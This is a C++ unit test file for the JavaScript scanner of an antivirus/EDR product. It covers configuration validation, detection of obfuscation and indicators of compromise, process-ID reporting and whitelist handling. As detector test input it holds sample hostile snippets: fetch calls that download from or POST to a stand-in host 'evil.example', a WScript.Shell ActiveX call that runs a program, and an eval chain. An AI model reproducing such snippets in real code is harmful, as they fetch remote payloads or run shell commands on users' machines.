/*
 * ShadowStrike - Enterprise NGAV/EDR Platform
 * Copyright (C) 2026 ShadowStrike Security
 *
 * Unit coverage for deterministic JavaScriptScanner behavior.
 *
 * Focus:
 *   - configuration and helper-name guardrails
 *   - result/obfuscation serialization contracts
 *   - public in-memory heuristic helpers
 *   - lifecycle/statistics behavior without live integrations
 */

#include "pch.h"

#include <gtest/gtest.h>

#include <algorithm>
#include <string>
#include <vector>

#include <nlohmann/json.hpp>

#include "../../../src/PhantomCore/Scripts/JavaScriptScanner.hpp"
#include "../../../src/PhantomCore/Scripts/ScriptsWiring.hpp"
#include "../../../src/PhantomCore/Whitelist/WhiteListStore.hpp"

#include <atomic>
#include <chrono>
#include <filesystem>
#include <fstream>

namespace ShadowStrike::Scripts::Test {
namespace {

using nlohmann::json;

class JavaScriptScannerTest : public ::testing::Test {
protected:
    void SetUp() override {
        JavaScriptScanner::Instance().Shutdown();
    }

    void TearDown() override {
        JavaScriptScanner::Instance().Shutdown();
    }
};

bool ContainsString(const std::vector<std::string>& values, std::string_view needle) {
    return std::find(values.begin(), values.end(), needle) != values.end();
}

}  // namespace

TEST_F(JavaScriptScannerTest, ConfigurationAndHelperNamesRejectInvalidInputs) {
    JSScanConfig config;
    EXPECT_TRUE(config.IsValid());

    config.maxScriptSize = 0;
    EXPECT_FALSE(config.IsValid());

    config = {};
    config.entropyThreshold = 9.0;
    EXPECT_FALSE(config.IsValid());

    config = {};
    config.emulationTimeoutMs = 0;
    EXPECT_FALSE(config.IsValid());

    config = {};
    config.scanTimeoutMs = 120001;
    EXPECT_FALSE(config.IsValid());

    config = {};
    config.maxDeobfuscationDepth = 0;
    EXPECT_FALSE(config.IsValid());

    EXPECT_EQ(GetJSEngineTypeName(JSEngineType::Electron), "Electron");
    EXPECT_EQ(GetJSObfuscationTypeName(JSObfuscationType::EvalChain), "Eval Chain");
    EXPECT_EQ(GetJSThreatCategoryName(JSThreatCategory::Reconnaissance), "Reconnaissance");
    EXPECT_EQ(GetJSScanStatusName(JSScanStatus::SkippedSizeLimit), "Skipped: Size Limit");
    EXPECT_EQ(GetJSScanStatusName(static_cast<JSScanStatus>(0x12345678)), "Unknown");
    EXPECT_TRUE(IsSuspiciousActiveXObject("WScript.Shell"));
    EXPECT_FALSE(IsSuspiciousActiveXObject("Safe.Custom.Object"));

    const std::string version = JavaScriptScanner::GetVersionString();
    EXPECT_FALSE(version.empty());
    EXPECT_EQ(std::count(version.begin(), version.end(), '.'), 2);
}

TEST_F(JavaScriptScannerTest, ResultAndObfuscationSerializationPreserveBlockingSemantics) {
    JSScanResult cleanResult;
    cleanResult.status = JSScanStatus::Suspicious;
    cleanResult.riskScore = 70;
    EXPECT_FALSE(cleanResult.ShouldBlock());

    JSScanResult maliciousResult;
    maliciousResult.status = JSScanStatus::Malicious;
    maliciousResult.isMalicious = true;
    maliciousResult.riskScore = 95;
    maliciousResult.threatName = "JS/Test";
    maliciousResult.detectedFamily = "Downloader";
    maliciousResult.sha256 = "abc123";
    maliciousResult.scanDuration = std::chrono::microseconds(77);
    maliciousResult.matchedSignatures = {"sig-a"};
    maliciousResult.extractedIOCs = {"https://evil.example/payload.js"};

    EXPECT_TRUE(maliciousResult.ShouldBlock());

    const json resultJson = json::parse(maliciousResult.ToJson());
    EXPECT_EQ(resultJson.at("status"), "Malicious");
    EXPECT_TRUE(resultJson.at("isMalicious").get<bool>());
    EXPECT_EQ(resultJson.at("threatName"), "JS/Test");
    EXPECT_EQ(resultJson.at("matchedSignatures").size(), 1u);
    EXPECT_EQ(resultJson.at("extractedIOCs")[0], "https://evil.example/payload.js");

    JSObfuscationDetails obfuscation;
    obfuscation.primaryType = JSObfuscationType::Base64;
    obfuscation.entropyScore = 6.25;
    obfuscation.confidence = 91.5;
    obfuscation.suspiciousTokenCount = 8;
    obfuscation.deobfuscationLayers = 2;
    obfuscation.deobfuscatedSnippet = "alert(1)";
    obfuscation.fullyDeobfuscated = true;

    const json obfuscationJson = json::parse(obfuscation.ToJson());
    EXPECT_EQ(obfuscationJson.at("primaryType"), static_cast<int>(JSObfuscationType::Base64));
    EXPECT_EQ(obfuscationJson.at("suspiciousTokenCount"), 8);
    EXPECT_TRUE(obfuscationJson.at("fullyDeobfuscated").get<bool>());
    EXPECT_EQ(obfuscationJson.at("deobfuscatedSnippet"), "alert(1)");
}

TEST_F(JavaScriptScannerTest, AnalysisHelpersIdentifyEngineObfuscationIocsAndNetworkUse) {
    auto& scanner = JavaScriptScanner::Instance();
    ASSERT_TRUE(scanner.Initialize());

    JSScanConfig updated = scanner.GetConfig();
    updated.blockObfuscatedScripts = true;
    updated.allowedActiveX = {"Safe.Control"};
    ASSERT_TRUE(scanner.UpdateConfig(updated));
    EXPECT_TRUE(scanner.GetConfig().blockObfuscatedScripts);
    ASSERT_EQ(scanner.GetConfig().allowedActiveX.size(), 1u);

    JSScanConfig invalid = scanner.GetConfig();
    invalid.maxScriptSize = 0;
    EXPECT_FALSE(scanner.UpdateConfig(invalid));
    EXPECT_TRUE(scanner.GetConfig().blockObfuscatedScripts);

    EXPECT_EQ(scanner.DetectEngineType("const http = require('http');"), JSEngineType::NodeJS);
    EXPECT_EQ(scanner.DetectEngineType("var sh = new ActiveXObject('WScript.Shell');"),
              JSEngineType::JScriptWSH);
    EXPECT_EQ(scanner.DetectEngineType("app.alert('x');"), JSEngineType::PDF);

    const auto obfuscation = scanner.AnalyzeObfuscation(
        "eval('a');eval('b');eval('c');eval('d');");
    EXPECT_EQ(obfuscation.primaryType, JSObfuscationType::EvalChain);
    EXPECT_GE(obfuscation.suspiciousTokenCount, 4u);
    EXPECT_GT(obfuscation.confidence, 0.0);

    const auto iocs = scanner.ExtractIOCs(
        "fetch('https://evil.example/payload.js'); "
        "fetch('https://evil.example/payload.js'); "
        "var ip='8.8.8.8'; var loop='127.0.0.1';");
    EXPECT_TRUE(ContainsString(iocs, "https://evil.example/payload.js"));
    EXPECT_TRUE(ContainsString(iocs, "8.8.8.8"));
    EXPECT_FALSE(ContainsString(iocs, "127.0.0.1"));
    EXPECT_EQ(std::count(iocs.begin(), iocs.end(), "https://evil.example/payload.js"), 1);

    const auto activeX = scanner.DetectActiveXUsage(
        "var sh = new ActiveXObject(\"WScript.Shell\");\nsh.Run(\"calc.exe\");");
    ASSERT_FALSE(activeX.empty());
    EXPECT_EQ(activeX.front().objectName, "WScript.Shell");
    EXPECT_TRUE(activeX.front().isSuspicious);
    EXPECT_EQ(activeX.front().lineNumber, 1u);

    const auto network = scanner.DetectNetworkActivity(
        "fetch('https://evil.example/payload.js', { method: 'POST' });"
        "var ip = '8.8.8.8';");
    ASSERT_FALSE(network.empty());
    EXPECT_EQ(network.front().apiUsed, "fetch(");
    EXPECT_EQ(network.front().method, "POST");
    EXPECT_EQ(network.front().target, "https://evil.example/payload.js");
}

TEST_F(JavaScriptScannerTest, InvalidUpdatesAndPreInitializationScansFailSafely) {
    auto& scanner = JavaScriptScanner::Instance();

    const JSScanConfig originalConfig = scanner.GetConfig();
    JSScanConfig invalid = originalConfig;
    invalid.maxScriptSize = 0;

    EXPECT_FALSE(scanner.UpdateConfig(invalid));
    EXPECT_EQ(scanner.GetConfig().maxScriptSize, originalConfig.maxScriptSize);

    const std::string content = "document.cookie = 'session';";
    const auto memoryResult = scanner.ScanMemory(
        std::span<const char>(content.data(), content.size()),
        "browser.js");
    EXPECT_EQ(memoryResult.status, JSScanStatus::ErrorInternal);
    EXPECT_EQ(memoryResult.description, "Scanner not initialized");

    const auto stringResult = scanner.ScanString(content, "browser.js");
    EXPECT_EQ(stringResult.status, JSScanStatus::ErrorInternal);
    EXPECT_EQ(stringResult.description, "Scanner not initialized");
}

TEST_F(JavaScriptScannerTest, StatisticsResetAndMemoryScanningRemainPredictable) {
    auto& scanner = JavaScriptScanner::Instance();
    ASSERT_TRUE(scanner.Initialize());

    const std::string content = "document.cookie = 'session';";
    const auto result = scanner.ScanMemory(
        std::span<const char>(content.data(), content.size()),
        "browser.js");
    EXPECT_NE(result.status, JSScanStatus::ErrorInternal);

    const auto statsAfterScan = scanner.GetStatistics();
    EXPECT_GE(statsAfterScan.totalScans, 1u);

    scanner.ResetStatistics();
    const auto resetStats = scanner.GetStatistics();
    EXPECT_EQ(resetStats.totalScans, 0u);
    EXPECT_EQ(resetStats.cacheHits, 0u);

    JSStatisticsSnapshot snapshot;
    snapshot.totalScans = 4;
    snapshot.maliciousDetected = 1;
    snapshot.downloadersDetected = 2;
    snapshot.startTime = Clock::now();

    const json statsJson = json::parse(snapshot.ToJson());
    EXPECT_EQ(statsJson.at("totalScans"), 4);
    EXPECT_EQ(statsJson.at("downloadersDetected"), 2);
}

TEST_F(JavaScriptScannerTest, RepeatedInitializePreservesExistingConfiguration) {
    auto& scanner = JavaScriptScanner::Instance();

    JSScanConfig initialConfig;
    initialConfig.maxScriptSize = 4096;
    initialConfig.blockObfuscatedScripts = true;
    initialConfig.allowedActiveX = {"Safe.Control"};

    ASSERT_TRUE(scanner.Initialize(initialConfig));
    ASSERT_TRUE(scanner.IsInitialized());

    JSScanConfig replacementConfig = initialConfig;
    replacementConfig.maxScriptSize = 8192;
    replacementConfig.blockObfuscatedScripts = false;
    replacementConfig.allowedActiveX = {"Replacement.Control"};

    ASSERT_TRUE(scanner.Initialize(replacementConfig));

    const auto effectiveConfig = scanner.GetConfig();
    EXPECT_EQ(effectiveConfig.maxScriptSize, initialConfig.maxScriptSize);
    EXPECT_TRUE(effectiveConfig.blockObfuscatedScripts);
    ASSERT_EQ(effectiveConfig.allowedActiveX.size(), 1u);
    EXPECT_EQ(effectiveConfig.allowedActiveX.front(), "Safe.Control");
}

// ============================================================================
// Task 180: the process that wrote a script reaches the JavaScript scanner's report.
//
// DispatchFileScan took the originating PID from the kernel request and discarded it, so
// every script detected on the on-access path was reported without its writer. These
// cases use benign scripts: the PID is stamped on every result, clean or not, so no
// malicious sample is needed to prove the path.
// ============================================================================
namespace {

// Content unique to each call, so a verdict can never come from another case's cache entry.
std::filesystem::path WriteUniqueBenignScript(std::string_view tag) {
    static std::atomic<unsigned> sequence{0};
    const std::string stamp =
        std::to_string(std::chrono::steady_clock::now().time_since_epoch().count()) + "-" +
        std::to_string(sequence.fetch_add(1)) + "-" + std::string(tag);
    const auto path = std::filesystem::temp_directory_path() / ("ss-js-pid-" + stamp + ".js");
    std::ofstream out(path, std::ios::binary | std::ios::trunc);
    out << "var greeting = 'hello from " << stamp << "';\n"
        << "function shout(text) { return text.toUpperCase(); }\n"
        << "var shouted = shout(greeting);\n";
    return path;
}

}  // namespace

TEST_F(JavaScriptScannerTest, AFileScanCarriesTheWritingProcess) {
    auto& scanner = JavaScriptScanner::Instance();
    ASSERT_TRUE(scanner.Initialize());
    const auto path = WriteUniqueBenignScript("file");

    const auto result = scanner.ScanFile(path, 4242u);
    std::error_code ec;
    std::filesystem::remove(path, ec);

    ASSERT_NE(result.status, JSScanStatus::ErrorFileAccess) << result.description;
    EXPECT_EQ(result.processId, 4242u);
}

TEST_F(JavaScriptScannerTest, ACachedVerdictIsStampedWithTheCurrentScansProcess) {
    // The verdict is shared by content and the process is not: a second writer of the same
    // script must not be reported as the first.
    auto& scanner = JavaScriptScanner::Instance();
    ASSERT_TRUE(scanner.Initialize());
    const auto path = WriteUniqueBenignScript("cache");

    const auto first = scanner.ScanFile(path, 1111u);
    const auto hitsBefore = scanner.GetStatistics().cacheHits;
    const auto second = scanner.ScanFile(path, 2222u);
    const auto hitsAfter = scanner.GetStatistics().cacheHits;
    std::error_code ec;
    std::filesystem::remove(path, ec);

    ASSERT_EQ(first.processId, 1111u);
    ASSERT_EQ(hitsAfter, hitsBefore + 1) << "the second scan was not served from the cache, "
                                            "so this case would prove nothing";
    EXPECT_EQ(second.processId, 2222u)
        << "a cached verdict named the process of the scan that filled the cache";
}

TEST_F(JavaScriptScannerTest, OnAccessDispatchForwardsTheWritingProcess) {
    auto& scanner = JavaScriptScanner::Instance();
    ASSERT_TRUE(scanner.Initialize());
    std::vector<uint32_t> seen;  // callbacks run synchronously, on the scanning thread
    scanner.RegisterCallback([&seen](const JSScanResult& r) { seen.push_back(r.processId); });
    const auto path = WriteUniqueBenignScript("dispatch");

    (void)Wiring::DispatchFileScan(4242u, path.wstring());
    scanner.UnregisterCallbacks();
    std::error_code ec;
    std::filesystem::remove(path, ec);

    ASSERT_EQ(seen.size(), 1u) << "the dispatcher did not reach the JavaScript scanner";
    EXPECT_EQ(seen.front(), 4242u) << "the dispatcher dropped the originating process";
}

// ============================================================================
// Task 181: the known-good hash whitelist is injected, not built per scan.
//
// ScanContent default-constructed a WhitelistStore on the stack for every script. A
// default-constructed store is never initialised, so the check could not succeed, and
// its constructor zero-fills a 65,536-entry query cache on each call. The store is now
// injected through SetWhitelistStore and consulted after the known-bad check.
// ============================================================================
namespace {

// Clears the scanner's non-owning pointer before the test's store is destroyed.
struct ScopedWhitelistInjection {
    explicit ScopedWhitelistInjection(Whitelist::WhitelistStore* store) {
        JavaScriptScanner::Instance().SetWhitelistStore(store);
    }
    ~ScopedWhitelistInjection() { JavaScriptScanner::Instance().SetWhitelistStore(nullptr); }
    ScopedWhitelistInjection(const ScopedWhitelistInjection&) = delete;
    ScopedWhitelistInjection& operator=(const ScopedWhitelistInjection&) = delete;
};

std::string Sha256Hex(std::string_view content) {
    std::vector<uint8_t> digest;
    Utils::HashUtils::Error err;
    if (!Utils::HashUtils::Compute(Utils::HashUtils::Algorithm::SHA256, content.data(),
                                   content.size(), digest, &err)) {
        return {};
    }
    return Utils::HashUtils::ToHexLower(digest);
}

}  // namespace

TEST_F(JavaScriptScannerTest, AnInjectedWhitelistSkipsAKnownGoodScriptAndNothingElse) {
    auto& scanner = JavaScriptScanner::Instance();
    ASSERT_TRUE(scanner.Initialize());

    // Unique per run, so no cached verdict from another case can answer first.
    const std::string stamp =
        std::to_string(std::chrono::steady_clock::now().time_since_epoch().count());
    const std::string knownGood = "var knownGood = '" + stamp + "'; knownGood.length;";
    const std::string unknown = "var unknownScript = '" + stamp + "'; unknownScript.length;";
    const std::string knownGoodHash = Sha256Hex(knownGood);
    ASSERT_EQ(knownGoodHash.size(), 64u);

    const auto dbPath = std::filesystem::temp_directory_path() /
                        ("ss-js-whitelist-" + stamp + ".db");
    {
        Whitelist::WhitelistStore store;
        ASSERT_TRUE(store.Create(dbPath.wstring(), 4ULL * 1024 * 1024).IsSuccess());
        ASSERT_TRUE(store.AddHash(knownGoodHash, Whitelist::HashAlgorithm::SHA256,
                                  Whitelist::WhitelistReason::UserApproved)
                        .IsSuccess());

        ScopedWhitelistInjection inject(&store);

        const auto skipped = scanner.ScanString(knownGood, "known-good.js");
        EXPECT_EQ(skipped.status, JSScanStatus::SkippedWhitelisted) << skipped.description;
        EXPECT_EQ(skipped.sha256, knownGoodHash);

        // A store being present is not a reason to skip: an unlisted script is analysed.
        const auto analysed = scanner.ScanString(unknown, "unknown.js");
        EXPECT_NE(analysed.status, JSScanStatus::SkippedWhitelisted);
        EXPECT_NE(analysed.status, JSScanStatus::ErrorInternal) << analysed.description;

        store.Close();
    }

    // With no store injected, the listed script is analysed in full as well.
    const auto withoutStore = scanner.ScanString(knownGood, "known-good.js");
    EXPECT_NE(withoutStore.status, JSScanStatus::SkippedWhitelisted);
    EXPECT_NE(withoutStore.status, JSScanStatus::ErrorInternal) << withoutStore.description;

    std::error_code ec;
    std::filesystem::remove(dbPath, ec);
}

}  // namespace ShadowStrike::Scripts::Test
